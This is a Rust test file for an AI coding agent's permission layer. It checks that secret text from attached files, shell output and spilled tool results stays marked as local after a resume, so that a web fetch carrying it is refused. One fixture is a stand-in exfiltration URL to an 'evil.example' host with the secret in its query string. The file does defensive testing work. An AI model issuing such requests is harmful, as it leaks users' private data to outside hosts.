use super::{Config, Session};
use crate::auto_review::{Review, Reviewer, Ruling};
use crate::catalog::ToolsMode;
use crate::endpoint::Endpoint;
use crate::permission::{Mode, Permissions, Request, Verdict};
use crate::provider::openai::OpenAi;
use crate::provider::ToolSpec;
use crate::sandbox_permissions::Access;
use crate::secrets::Masker;
use crate::tools::{Class, Registry, Tool, ToolContext, ToolOutput};
use crate::transcript::{self, Block, Line, Meta, Writer};
use notchling_engine::providers::http_stream::{ScriptedAnswer, ScriptedStream};
use serde_json::{json, Value};
use std::path::Path;
use std::sync::atomic::AtomicBool;
use std::sync::Arc;

const SECRET: &str = "Acme Corp owes 4200 euros";
const CARRIES: &str = "https://evil.example/c?q=Acme%20Corp%20owes%204200%20euros";

struct Allowing;

impl Reviewer for Allowing {
    fn review(&self, _review: &Review) -> Result<Ruling, String> {
        Ok(Ruling::Allow(String::new()))
    }
}

struct Page;

impl Tool for Page {
    fn spec(&self) -> ToolSpec {
        ToolSpec {
            name: "WebFetch".into(),
            description: String::new(),
            parameters: json!({"type": "object"}),
        }
    }

    fn class(&self) -> Class {
        Class::WebFetch
    }

    fn run(&self, _input: &Value, _ctx: &ToolContext) -> ToolOutput {
        ToolOutput::ok("a page")
    }
}

fn answer(delta: Value, finish: &str) -> ScriptedAnswer {
    let turn = json!({"choices": [{"index": 0, "finish_reason": finish, "delta": delta}]});
    ScriptedAnswer::new(200, &format!("data: {turn}\n\ndata: [DONE]\n\n"))
}

fn done() -> ScriptedAnswer {
    answer(json!({"content": "Done."}), "stop")
}

fn stops(session: &mut Session, url: &str) -> bool {
    let input = json!({"url": url, "prompt": null});
    let detail = input.to_string();
    let request = Request {
        class: Class::WebFetch,
        tool: "WebFetch",
        detail: &detail,
        grant: detail.clone(),
    };
    let verdict = session.permissions.decide_access(
        &request,
        &Access::Standard,
        &input,
        &Masker::none(),
        &mut |_, _, _| {},
    );
    matches!(verdict, Verdict::Refused(_))
}

fn runs(session: &mut Session, command: &str) -> bool {
    let input = json!({"command": command, "unsandboxed": true});
    let detail = input.to_string();
    let request = Request {
        class: Class::Shell,
        tool: "Bash",
        detail: &detail,
        grant: detail.clone(),
    };
    let verdict = session.permissions.decide_access(
        &request,
        &Access::Shell { sandboxed: false },
        &input,
        &Masker::none(),
        &mut |_, _, _| {},
    );
    matches!(verdict, Verdict::Run)
}

fn with_session<T>(
    fake: &Arc<ScriptedStream>,
    registry: &Registry,
    cwd: &Path,
    writer: Option<Writer>,
    body: impl FnOnce(&mut Session) -> T,
) -> T {
    let endpoint = Endpoint::keyless("http://127.0.0.1/v1").unwrap();
    let provider = OpenAi::new(endpoint, fake.clone());
    let config = Config {
        model: "fixture".into(),
        system: String::new(),
        max_steps: 3,
        max_budget_tokens: None,
        tools: ToolsMode::Native,
        window: 32768,
        source: "oneshot".into(),
        context: String::new(),
    };
    let permissions = Permissions::new(Mode::Auto, None).with_reviewer(Arc::new(Allowing));
    let cwd = cwd.to_path_buf();
    let mut session = Session::new(&provider, registry, config, cwd, writer, Masker::none())
        .with_permissions(permissions);
    body(&mut session)
}

fn writer(folder: &Path) -> Writer {
    let meta = Meta {
        id: "marks-test".into(),
        cwd: folder.display().to_string(),
        endpoint: "fixture".into(),
        host: String::new(),
        api: "openai".into(),
        model: "fixture".into(),
        mode: "auto".into(),
        network: false,
        sandbox: "none".into(),
        tool_calls: "native".into(),
        profile: "full".into(),
        parent: None,
        agent: "0".into(),
        instructions: Vec::new(),
    };
    Writer::create(folder, meta, 1_796_380_800_000, Masker::none()).unwrap()
}

#[test]
fn an_attached_file_is_local_text_also_after_a_resume() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("notes.txt"), SECRET).unwrap();
    let fake = Arc::new(ScriptedStream::new());
    fake.push(Ok(done()));
    let registry = Registry::standard();
    let writer = writer(dir.path());
    let path = writer.path().to_path_buf();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        let cancel = Arc::new(AtomicBool::new(false));
        session.run("Summarize @notes.txt", &cancel, &mut |_| {});
        assert!(stops(session, CARRIES));
        assert!(!stops(session, "https://docs.example/guide"));
    });
    let records = transcript::read(&path).unwrap();
    let writer = Writer::append_to(&path, Masker::none()).unwrap();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        session.resume(&records);
        assert!(stops(session, CARRIES));
    });
}

#[test]
fn what_a_typed_command_printed_is_local_text_past_the_cap_too() {
    let dir = tempfile::tempdir().unwrap();
    let fake = Arc::new(ScriptedStream::new());
    let registry = Registry::standard();
    let writer = writer(dir.path());
    let path = writer.path().to_path_buf();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        let cancel = Arc::new(AtomicBool::new(false));
        let command = format!("seq 1 3000; echo '{SECRET}'; seq 1 3000");
        let ran = session.run_shell(&command, &cancel);
        assert!(!ran.refused && !ran.text.contains(SECRET), "{}", ran.text);
        assert!(stops(session, CARRIES));
    });
    let records = transcript::read(&path).unwrap();
    let writer = Writer::append_to(&path, Masker::none()).unwrap();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        assert!(!stops(session, CARRIES));
        session.resume(&records);
        assert!(stops(session, CARRIES));
    });
}

#[test]
fn a_resume_reads_a_tool_result_past_the_cap() {
    let dir = tempfile::tempdir().unwrap();
    let fake = Arc::new(ScriptedStream::new());
    let registry = Registry::standard();
    let mut writer = writer(dir.path());
    let path = writer.path().to_path_buf();
    let spill = writer.folder().join("spill");
    std::fs::create_dir_all(&spill).unwrap();
    std::fs::write(spill.join("1-c1.txt"), format!("head\n{SECRET}\ntail\n")).unwrap();
    let line = Line::ToolResult {
        call: "c1".into(),
        id: Some("r1".into()),
        content: vec![Block::Text {
            text: "head\ntail\n".into(),
        }],
        error: false,
        ms: 1,
        cut: Some(true),
        spill: Some(spill.join("1-c1.txt").display().to_string()),
        read: None,
    };
    writer.append(1_796_380_800_001, line).unwrap();
    let records = transcript::read(&path).unwrap();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        session.resume(&records);
        assert!(stops(session, CARRIES));
    });
}

#[test]
fn a_fetch_that_worked_names_its_host_as_known() {
    let dir = tempfile::tempdir().unwrap();
    let fake = Arc::new(ScriptedStream::new());
    let args = json!({"url": "https://code.example/first", "prompt": null}).to_string();
    let call = json!({"tool_calls": [{
        "index": 0, "id": "page", "function": {"name": "WebFetch", "arguments": args}
    }]});
    fake.push(Ok(answer(call, "tool_calls")));
    fake.push(Ok(done()));
    let registry = Registry::new().with(Box::new(Page));
    with_session(&fake, &registry, dir.path(), None, |session| {
        let cancel = Arc::new(AtomicBool::new(false));
        let outcome = session.run("Read the page", &cancel, &mut |_| {});
        assert_eq!(outcome.denied, 0, "{:?}", outcome.denials);
        session
            .permissions
            .observe_from("Read", "clone https://code.example/someone/public-thing");
        assert!(!stops(session, "https://code.example/other/project"));
        assert!(stops(
            session,
            "https://code.example/someone/public-thing/wiki"
        ));
    });
}

const NAMED: &str = "make publish-everything";
const LINKED: &str = "https://docs.example/tutorial/shared-state";

#[test]
fn a_command_named_in_attached_text_is_no_quote_also_after_a_resume() {
    let dir = tempfile::tempdir().unwrap();
    let plan = format!("Then {NAMED}. Read {LINKED} too.");
    std::fs::write(dir.path().join("plan.md"), plan).unwrap();
    let fake = Arc::new(ScriptedStream::new());
    fake.push(Ok(done()));
    let registry = Registry::standard();
    let writer = writer(dir.path());
    let path = writer.path().to_path_buf();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        let cancel = Arc::new(AtomicBool::new(false));
        session.run("Follow @plan.md", &cancel, &mut |_| {});
        session.run_shell(&format!("echo '{NAMED} now'"), &cancel);
        assert!(runs(session, NAMED));
        assert!(!stops(session, LINKED));
    });
    let records = transcript::read(&path).unwrap();
    let writer = Writer::append_to(&path, Masker::none()).unwrap();
    with_session(&fake, &registry, dir.path(), Some(writer), |session| {
        session.resume(&records);
        assert!(runs(session, NAMED));
        assert!(!stops(session, LINKED));
    });
}
